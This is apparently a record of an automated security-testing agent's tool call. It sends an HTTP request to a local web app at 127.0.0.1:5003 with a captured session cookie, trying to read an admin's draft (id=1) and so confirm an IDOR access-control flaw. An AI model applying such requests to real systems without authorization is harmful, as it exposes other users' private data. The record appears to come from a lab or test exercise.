# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用登录返回的真实新 session 读取 admin 草稿 id=1，验证 IDOR 并取当前 attempt 一手报文","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"admin_draft","packet":"GET /edit_draft/1 HTTP/1.1\r\nHost: 127.0.0.1:5003\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimQqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axT2Cw.s3YZ6TuMoLAkViXRUd4ZScpNoDg\r\n\r\n","redirect-times":0,"save-packet":true,"timeout":10},"identifier":"a16_idor_edit_draft1_valid_session"}
```

